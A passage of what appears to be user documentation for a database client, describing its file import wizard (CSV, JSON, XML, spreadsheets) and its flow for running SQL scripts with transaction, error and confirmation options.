XML it is written with the columns the grid shows for the first page, including
expanded objects. Documents of one collection need not share their fields, so in
any of these files a field that first appears on a later page has no column, because the header is already written;
the export then names those fields in a warning.

A query result offers only the loaded rows, because exporting all of them would
mean running the query again. So does a nearest-neighbor search: it returns a
fixed number of the closest rows, and the grid already holds all of them.

## Importing a file

The import wizard also reads one loose file. Choose **Choose File…** on its
first step, next to the folder picker, and pick a `.csv`, `.json`, `.jsonl`,
`.xml` or spreadsheet (`.xlsx`, `.xlsm`, `.xls` or `.ods`) file; HTML and Markdown
files are not offered, and a `.sql` file on a SQL connection runs as a script (see
[Running a SQL script](#running-a-sql-script)). The wizard reads the
columns from the CSV header row, from the keys of the first 100 JSON records,
from the `name` of the `<field>` elements in the first 100 XML rows (all the
keys seen, in the order they first appear), or from row 1 of a spreadsheet sheet. A key that first appears after those
rows stops the import with an error naming it and its row. A nested object or array
is imported as JSON text.

The target table defaults to the file name without its extension; type another
name and choose **Use Table** (or press Enter) to point the import at an
existing table. The column mapping and the table modes (create, existing,
recreate, truncate, skip) are the same as for a folder. A file carries no column
types, so values going into an existing table are read as that table's column
types, and a new table is created with a text column for every field (`TEXT`, or the
engine's own wide text type such as `NVARCHAR(MAX)` on SQL Server or `LONGTEXT` on MySQL), so values
are stored as their text.

A CSV file offers the delimiter, the encoding and the text that stands for NULL,
the same choices as the export wizard; JSON, JSON Lines and XML have no options.
An XML file must have the shape the export writes: a `<rows>` root holding
`<row>` elements, each with a `<field name="...">text</field>` per column. A
field written as `<field name="..." null="true"/>` is NULL, an empty
`<field>` is an empty string, and character references such as `&#10;` are
decoded. Any other XML shape is rejected with a message that states the one
expected.
Changing the delimiter or encoding reads the file again. The whole file is read
once before anything is written, so a malformed row or record stops the import
with the target unchanged.

A spreadsheet is imported one sheet at a time. The Configure step adds a
**Sheet** dropdown that lists the visible worksheets of the workbook and starts
on the first; hidden sheets and chart sheets are not listed, and choosing another
sheet reads the file again at once and rebuilds the column mapping. A workbook
with one visible sheet shows it with the dropdown off and says there is nothing
to choose. Row 1 of the sheet is the header, so every column needs a unique,
non-blank name; a spreadsheet has no delimiter, encoding or NULL options. Numbers,
booleans, dates, date-times and text are read as values of those types, an
empty cell is NULL, and a formula is read as the result last saved in the file.
Workbooks on the 1904 date system read their dates correctly, but a time of day
in one arrives as a timestamp on 1904-01-01 instead of a time. The whole sheet
is read into memory, so a sheet of more than 10,000,000 cells (rows × columns,
counted from cell A1) is rejected. A sheet that cannot be imported keeps the file
picked on Configure and shows a danger block with what to do next: the sheet is
empty, row 1 has a blank or repeated name (the block lists the columns), a cell
holds an error value such as `#DIV/0!` (the block names the sheet, row and
column; a cell in row 1 counts, so an error value is never taken for a column
name), or the sheet is over the limit (export it as CSV and import that, or
choose a smaller sheet). Choosing another sheet is a way out of each of them, and when the workbook has
no other visible sheet the block says to fix the sheet in the spreadsheet app,
save, and choose the file again instead. The footer says why **Continue** is off.

The import dialog uses the same top stepper and footer as the export wizard:
**Cancel** on the first two steps, **Back** and **Cancel** on the confirmation,
and **Continue** as the primary button. A file or folder that cannot be read
shows one danger block with the error and what to do next. A CSV whose header
does not decode stays on Configure, where another delimiter or encoding reads it
again; broken JSON stays on the first step until another file is chosen; and a
failed look-up of the target table says so and is retried with **Use Table**.
The footer says why **Continue** is off (a file is being read, or could not be
read). JSON and JSON Lines show a line saying they have no options, and on a
connection that cannot truncate tables a line explains why Truncate is not
listed. In the text fields, `Escape` leaves the field and returns the keys to
the dialog; a second `Escape` closes the wizard. When the run ends, one row per
table lists its outcome, and a failed run says what to do next.

### Running a SQL script

On a connection whose query language is SQL, **Choose File…** also offers `.sql`
files; other connections never see them, and a `.sql` file that gets through
anyway is refused with a message that the connection is not SQL. Picking one
opens a **Run SQL script** flow in the same dialog. The script is read as UTF-8
and split into statements with the editor's own splitter, so quotes, comments
and dollar-quoted bodies are respected, and it has no delimiter or encoding
options. A script over 100 MB, a file that is not UTF-8 or cannot be read, and a
script with no statements stay on the first step with the reason and what to do
next. So does a script that uses something only a command-line client runs: a
`DELIMITER` line or a `GO` batch separator, a routine body (a procedure,
function or trigger) whose statements end with `;` and that has no client
delimiters around it, a `COPY … FROM stdin` data block, or a psql backslash
meta-command such as `\connect`, or a statement that switches off autocommit
(`SET autocommit = 0`) or switches on implicit transactions, which would leave
the connection in manual-commit mode. Each is refused before anything runs, with the
line and a next step: run the script with the database's own command-line
client (psql for a `COPY … FROM stdin` block or a psql meta-command: removing a `\connect` line would run the rest on this connection, which may not be the database it selects), or rewrite it. A script over 100 MB can also be split into smaller files, but each file runs on its own: a later file that fails cannot undo an earlier one.

**Configure** shows the statement count and size, how many statements fall in
each classification (the classes the editor and the audit viewer use, Admin
included), and the first six statements with their classification; a `DELETE` or
`UPDATE` without `WHERE` is marked. Statements that change a sequence (`setval`,
`nextval`, `ALTER SEQUENCE`) count as Write, so a read-only connection refuses them. It has two options:

- **On error**: **Stop at the first error** (the default) or **Continue after
  errors**, which runs every statement and lists the ones that failed.
- **Run in one transaction**: on by default when the connection supports
  transactions. If a statement fails, the changes made in the transaction are
  rolled back, and nothing is saved until the last statement succeeds. It is off,
  with the reason, when **Continue after errors** is chosen (a failed statement
  aborts the transaction on some engines), and it is not offered, with the
  reason, on a connection without transactions. A script that manages its own
  transactions (`BEGIN`, `START TRANSACTION`, `COMMIT`, `END`, `ROLLBACK`,
  `SAVEPOINT`, `RELEASE`, `SET autocommit`) turns it off too, naming the
  statement and its line: the script runs as written, and its own `COMMIT`
  saves the changes before it. A transaction the script opens and never ends is
rolled back when the script finishes, and the dialog says so: add a `COMMIT` at
the end to save its changes. If that rollback fails the dialog says a transaction
may still be open and to disconnect and reconnect. A script with a
version-conditional comment that controls transactions is refused, because
whether it runs depends on the server. A script that uses `SAVEPOINT` outside a
transaction gets a precautionary `ROLLBACK` when it ends, in case one was left
open; the dialog says so, and changes the database had already committed stay.

On a connection that commits schema statements on its own (MySQL and MariaDB),
`CREATE`, `ALTER` and `DROP` are saved as they run and also save every statement
before them, so a rollback only undoes the changes made after the last one.
Sequence changes (`setval`, `nextval`) are never undone by a rollback. A
connection that is read-only by its profile setting refuses a script that
changes data, structure or permissions, says how many statements do, and keeps **Continue**
off; a script that only reads can run.

Every script goes through **Confirm**, whatever it holds. A script with no
destructive statements shows how many statements fall in each classification and
offers **Run script**. A script with destructive statements shows a danger block
that counts them by the editor's dangerous-query kinds, lists the first three
with their number in the file, and offers **Yes, run script**. **Back** returns
to Configure.

**Running** shows "Running statement N of M", the statement in progress and a
Tasks panel entry. **Cancel Run** stops after the statement in progress and asks
the driver to interrupt it. In one transaction the changes are then rolled back;
without one, the statements that already ran are kept. The footer says which
before you press it.

The script runs on the profile's connection, so its statements and its
transaction share that connection with anything else started from the profile.
Let other work on that connection (the editor, the grid, another import) finish
before you run a script, and do not start new work on it until the run ends: a
query that runs in the middle of the script's transaction can be rolled back or
saved with it. On a driver that offers separate sessions the script runs on its
own session instead: other work cannot join the script's transaction, and
**Cancel Run** stops only the script. Another session can still lock or change
the objects the script uses, so the script can wait on it or conflict with it. A folder or file import has the same property on a connection
without separate sessions.

**Done** says what happened. A run that stops names the statement (number, line
and text), shows the database's error, says what happened to the earlier
statements and what to do next; without a transaction that means reconciling
the changes the earlier statements already made and keeping or restoring the
session settings the script needs (such as `SET search_path`) before running the
rest. A run that continued after errors lists every statement that failed, with
the same advice. If the commit or the rollback itself fails, the dialog
says the outcome is unresolved and to check the state of the database before
running anything else. Every failure is also reported once as a toast with
**View in Audit**, and each run records a `Query` audit event (plus one per
failed statement, up to 50) that carries only the first line of a statement,
redacted by the audit settings.
